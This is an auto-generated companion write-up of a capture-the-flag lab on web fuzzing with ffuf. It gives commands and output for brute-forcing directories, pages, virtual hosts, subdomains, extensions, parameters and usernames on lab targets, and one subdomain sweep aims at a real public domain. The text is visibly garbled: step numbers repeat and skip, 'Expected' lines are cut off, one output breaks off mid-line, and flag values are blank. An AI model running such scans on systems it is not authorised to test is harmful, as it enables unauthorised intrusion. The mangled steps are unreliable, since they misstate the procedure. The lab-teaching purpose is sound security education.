# Attacking Web Applications with Ffuf: Solving the CTF Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-57F229227369DC24`
> Repository: Hope0351/CTF-collection
> Original path: 02-web/writeups/medium/attacking-web-applications-with-ffuf-solving-the-ctf-challenge-c22263cf67e1.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/attacking-web-applications-with-ffuf-solving-the-ctf-challenge-c22263cf67e1.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Ffuf is a powerful and fast web fuzzer written in Go. It allows security researchers and penetration testers to discover hidden files, directories, and other web application vulnerabilities by performing recursive and brute-force searches. Ffuf is known for its speed and flexibility, making it an excellent tool for CTF challenges.

## Concept

Reproduce the documented solution for Attacking Web Applications with Ffuf: Solving the CTF Challenge and recover the flag.

## Objective

Reproduce the documented solution for Attacking Web Applications with Ffuf: Solving the CTF Challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 5/11 snippets parsed; none executed.

## Indicators

- Step 1: Discovering Hidden Directories
- Step 2: Fuzzing the ‘/blog’ Directory
- Step 4: Discovering the Swag Shop Sub-Domain
- Step 5: VHost Fuzzing

## Tools

ffuf, burpsuite, curl

## Phases

### recon: Step 1: Discovering Hidden Directories

To begin the challenge, we execute Ffuf with a wordlist containing common directory names and the target URL http://{target_ip}:53339/FUZZ. The command looks like this: Based on the output, Ffuf discovers the following directories: /blog (Status: 301, Size: 322) /forum (Status: 301, Size: 323) The directory we need to find in this step is /forum.

```bash
sudo ffuf -w /opt/useful/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://{target_ip}:53339/FUZZ

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v1.4.1-dev
________________________________________________

:: Method : GET
:: URL : http://{target_ip}:53339/FUZZ
:: Wordlist : FUZZ: /opt/useful/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response status: 200,204,301,302,307,401,403,405,500
________________________________________________

# Suite 300, San Francisco, California, 94105, USA. [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
blog [Status: 301, Size: 322, Words: 20, Lines: 10, Duration: 0ms]
# directory-list-2.3-small.txt [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# Copyright 2007 James Fisher [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# or send a letter to Creative Commons, 171 Second Street, [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# This work is licensed under the Creative Commons [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# on atleast 3 different hosts [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# Priority ordered case sensative list, where entries were found [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
[Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
# Attribution-Share Alike 3.0 License. To view a copy of this [Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
forum [Status: 301, Size: 323, Words: 20, Lines: 10, Duration: 0ms]
[Status: 200, Size: 986, Words: 423, Lines: 56, Duration: 0ms]
:: Progress: [87664/87664] :: Job [1/1] :: 9901 req/sec :: Duration: [0:02:06] :: Errors: 0 ::After running the command, Ffuf starts scanning the target URL with the provided wordlist. It sends multiple requests and analyzes the responses to identify existing directories. The output reveals the discovered directories along with their corresponding HTTP response status codes, sizes, words, lines, and durations.
```

**Expected:** output, Ffuf discovers the following directories: /blog (Status: 301, Size: 322) /forum (Status: 301, Size: 323) The directory we need to find in this step is /forum.

### analysis: Step 2: Fuzzing the ‘/blog’ Directory

In the second step, we need to fuzz the /blog directory and find all the pages within it. One of these pages is expected to contain a flag. We use Ffuf again to perform the fuzzing operation with the wordlist and target URL http://{target_ip}:53339/blog/FUZZ.php. The command is as follows: Ffuf executes the fuzzing operation, sending multiple requests to the target URL with different filenames. It analyzes the responses and provides output with details similar to the previous step. After the f

```bash
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://{target_ip}:53339/blog/FUZZ.php

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v1.4.1-dev
________________________________________________

:: Method : GET
:: URL : http://{target_ip}:53339/blog/FUZZ.php
:: Wordlist : FUZZ: /opt/useful/SecLists/Discovery/Web-Content/directory-list-2.3-small.txt
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response status: 200,204,301,302,307,401,403,405,500
________________________________________________

# [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# This work is licensed under the Creative Commons [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# directory-list-2.3-small.txt [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# license, visit http://creativecommons.org/licenses/by-sa/3.0/ [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# Attribution-Share Alike 3.0 License. To view a copy of this [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 1ms]
# Suite 300, San Francisco, California, 94105, USA. [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 1ms]
home [Status: 200, Size: 1046, Words: 438, Lines: 58, Duration: 1ms]
# or send a letter to Creative Commons, 171 Second Street, [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 1ms]
# [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 1ms]
# Copyright 2007 James Fisher [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 2ms]
# Priority ordered case sensative list, where entries were found [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 1ms]
# on atleast 3 different hosts [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
# [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
index [Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 0ms]
[Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 0ms]
[Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 0ms]
:: Progress: [87664/87664] :: Job [1/1] :: 18307 req/sec :: Duration: [0:01:56] :: Errors: 0 ::
```

**Expected:** output with details similar to the previous step.

### recon: Step 4: Discovering the Swag Shop Sub-Domain

In the final step, we perform a sub-domain fuzzing test on hackthebox.eu to discover the online Swag Shop of HackTheBox. We use Ffuf with a wordlist of subdomains and the target URL http://FUZZ.hackthebox.eu/. The command is as follows: store.hackthebox.eu (Status: 200, Size: ..., Words: ..., Lines: ...) The full domain of the HackTheBox Swag Shop is store.hackthebox.eu.

```bash
ffuf -w /opt/useful/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://FUZZ.hackthebox.eu/

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v1.4.1-dev
________________________________________________

:: Method : GET
:: URL : http://FUZZ.hackthebox.eu/
:: Wordlist : FUZZ: /opt/useful/SecLists/Discovery/DNS/subdomains-top1million-5000.txt
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response status: 200,204,301,302,307,401,403,405,500
________________________________________________

dev [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 22ms]
mail [Status: 301, Size: 236, Words: 9, Lines: 7, Duration: 14ms]
forum [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 33ms]
www [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 57ms]
:: Progress: [112/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 69 ::: Progress: [169/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 125 app [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 35ms]
:: Progress: [171/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 127 forums [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 42ms]
:: Progress: [177/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 132 store [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 57ms]
:: Progress: [179/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 133 help [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 28ms]
:: Progress: [186/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 139 dev2 [Status: 301, Size: 0, Words: 1, Lines: 1, Duration: 18ms]
:: Progress: [211/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 163 api [Status: 301, Size: 162, Words: 5, Lines: 8, Duration: 76ms]
:: Progress: [270/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 221 :: Progress: [313/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 263 calendar [Status: 302, Size: 249, Words: 9, Lines: 7, Duration: 9ms]
:: Progress: [389/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 339 billing [Status: 301, Size: 162, Words: 5, Lines: 8, Duration: 11ms]
:: Progress: [434/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 383 :: Progress: [443/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 391 MAIL [Status: 301, Size: 236, Words: 9, Lines: 7, Duration: 11ms]
:: Progress: [502/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 450 :: Progress: [567/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 514 :: Progress: [605/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 552 :: Progress: [650/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 597 :: Progress: [690/4997] :: Job [1/1] :: 0 req/sec :: Duration: [0:
```

### analysis: Step 5: VHost Fuzzing

The first challenge requires us to perform a VHost fuzzing scan on the domain ‘academy.htb’ and identify any additional VHosts. To accomplish this, we use the ffuf tool with the following command: The scan result reveals the existence of two VHosts: ‘test.academy.htb’ and ‘admin.academy.htb’.

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://{target_ip}:42671/ -H 'Host: FUZZ.academy.htb' -ms 0

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v2.0.0-dev
________________________________________________

:: Method : GET
:: URL : http://{target_ip}:42671/
:: Wordlist : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
:: Header : Host: FUZZ.academy.htb
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response size: 0
________________________________________________

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 59ms]
* FUZZ: test

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 4155ms]
* FUZZ: admin

:: Progress: [4989/4989] :: Job [1/1] :: 578 req/sec :: Duration: [0:00:11] :: Errors: 0 ::
```

**Expected:** reveals the existence of two VHosts: ‘test.

### analysis: Step 6: Parameter Fuzzing

In the second challenge, we need to run a parameter fuzzing scan on a specific webpage and determine the accepted parameter. Using the ffuf tool, we execute the following command: The scan output indicates that the parameter ‘key’ is accepted by the webpage.

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ -u http://admin.academy.htb:34138/admin/admin.php?FUZZ=key -fs 798
user
```

**Expected:** output indicates that the parameter ‘key’ is accepted by the webpage.

### analysis: Step 7: Wordlist Creation and POST Request

For the third challenge, we have to create a wordlist called ‘ids.txt,’ identify the accepted value through a fuzzing scan, and use it in a ‘POST’ request with ‘curl’ to retrieve the flag. Let’s follow these steps: Create the wordlist ‘ids.txt’ with the desired values. Perform a fuzzing scan using ffuf to identify the accepted value for the 'id' parameter: The response contains the flag: .

```bash
ffuf -w ids.txt:FUZZ -u http://admin.academy.htb:34138/admin/admin.php -X POST -d 'id=73' -H 'Content-Type: application/x-www-form-urlencoded'
```

### analysis: Step 1: Sub-Domain/VHost and Extension Fuzzing

In the fourth challenge, we are tasked with running a sub-domain/VHost fuzzing scan on ‘.academy.htb’ and identifying all the sub-domains. We employ ffuf once again: The scan output reveals three sub-domains: ‘test.academy.htb,’ ‘archive.academy.htb,’ and ‘faculty.academy.htb.’ Before running the page fuzzing scan, it’s recommended to perform an extension fuzzing scan. The goal is to identify the different extensions accepted by the domains. We can accomplish this with the following command: One

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://{target_ip}:47287/ -H 'Host: FUZZ.academy.htb' -ms 0

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v2.0.0-dev
________________________________________________

:: Method : GET
:: URL : http://{target_ip}:47287/
:: Wordlist : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
:: Header : Host: FUZZ.academy.htb
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response size: 0
________________________________________________

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 63ms]
* FUZZ: test

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 61ms]
* FUZZ: archive

[Status: 200, Size: 0, Words: 1, Lines: 1, Duration: 67ms]
* FUZZ: faculty

:: Progress: [4989/4989] :: Job [1/1] :: 578 req/sec :: Duration: [0:00:09] :: Errors: 0 ::
```

**Expected:** output reveals three sub-domains: ‘test.

### analysis: Step 1: Sub-Domain/VHost and Extension Fuzzing (command 2)

In the fourth challenge, we are tasked with running a sub-domain/VHost fuzzing scan on ‘.academy.htb’ and identifying all the sub-domains. We employ ffuf once again: The scan output reveals three sub-domains: ‘test.academy.htb,’ ‘archive.academy.htb,’ and ‘faculty.academy.htb.’ Before running the page fuzzing scan, it’s recommended to perform an extension fuzzing scan. The goal is to identify the different extensions accepted by the domains. We can accomplish this with the following command: One

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ -u http://{target_ip}:47287/indexFUZZ

/'___\ /'___\ /'___\
/\ \__/ /\ \__/ __ __ /\ \__/
\ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
\ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
\ \_\ \ \_\ \ \____/ \ \_\
\/_/ \/_/ \/___/ \/_/

v2.0.0-dev
________________________________________________

:: Method : GET
:: URL : http://{target_ip}:47287/indexFUZZ
:: Wordlist : FUZZ: /usr/share/seclists/Discovery/Web-Content/web-extensions.txt
:: Follow redirects : false
:: Calibration : false
:: Timeout : 10
:: Threads : 40
:: Matcher : Response status: 200,204,301,302,307,401,403,405,500
________________________________________________

[Status: 200, Size: 985, Words: 423, Lines: 55, Duration: 63ms]
* FUZZ: .php

[Status: 403, Size: 281, Words: 20, Lines: 10, Duration: 61ms]
* FUZZ: .phps

:: Progress: [40/40] :: Job [1/1] :: 0 req/sec :: Duration: [0:00:00] :: Errors: 0 ::The scan output indicates that the extensions ‘.php’ and ‘.phps’ are accepted.
```

**Expected:** output reveals three sub-domains: ‘test.

### analysis: Step 1: Sub-Domain/VHost and Extension Fuzzing (command 3)

In the fourth challenge, we are tasked with running a sub-domain/VHost fuzzing scan on ‘.academy.htb’ and identifying all the sub-domains. We employ ffuf once again: The scan output reveals three sub-domains: ‘test.academy.htb,’ ‘archive.academy.htb,’ and ‘faculty.academy.htb.’ Before running the page fuzzing scan, it’s recommended to perform an extension fuzzing scan. The goal is to identify the different extensions accepted by the domains. We can accomplish this with the following command: One

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt:FUZZ -u http://faculty:47287/indexFUZZ
.php7
```

**Expected:** output reveals three sub-domains: ‘test.

### analysis: Challenge 5: Parameter Identification and Fuzzing

In the fifth challenge, we need to identify the parameters accepted by a specific page obtained in the previous step. We run the following command to achieve this: The scan output reveals two parameters: ‘user’ and ‘username.’ Next, we are required to fuzz the identified parameters with working values to retrieve the flag. We can accomplish this using the following command: The response contains the flag: .

```bash
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u http://faculty.academy.htb:PORT/courses/linux-security.php7 -X POST -d 'FUZZ=key' -H 'Content-Type: application/x-www-form-urlencoded'
ffuf -w /opt/useful/SecLists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ -u http://faculty.academy.htb:30796/courses/linux-security.php7 -X POST -d 'FUZZ=key' -H 'Content-Type: application/x-www-form-urlencoded' -fs 774
```

**Expected:** output reveals two parameters: ‘user’ and ‘username.

### analysis: Challenge 5: Parameter Identification and Fuzzing (command 2)

In the fifth challenge, we need to identify the parameters accepted by a specific page obtained in the previous step. We run the following command to achieve this: The scan output reveals two parameters: ‘user’ and ‘username.’ Next, we are required to fuzz the identified parameters with working values to retrieve the flag. We can accomplish this using the following command: The response contains the flag: .

```bash
ffuf -w /opt/useful/SecLists/Usernames/xato-net-10-million-usernames.txt:FUZZ -u http://faculty.academy.htb:30401/courses/linux-security.php7 -X POST -d 'username=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded'
ffuf -w /opt/useful/SecLists/Usernames/xato-net-10-million-usernames.txt:FUZZ -u http://faculty.academy.htb:30401/courses/linux-security.php7 -X POST -d 'username=FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -fs 781
```

**Expected:** output reveals two parameters: ‘user’ and ‘username.

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `02-web/writeups/medium/attacking-web-applications-with-ffuf-solving-the-ctf-challenge-c22263cf67e1.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/02-web/writeups/medium/attacking-web-applications-with-ffuf-solving-the-ctf-challenge-c22263cf67e1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
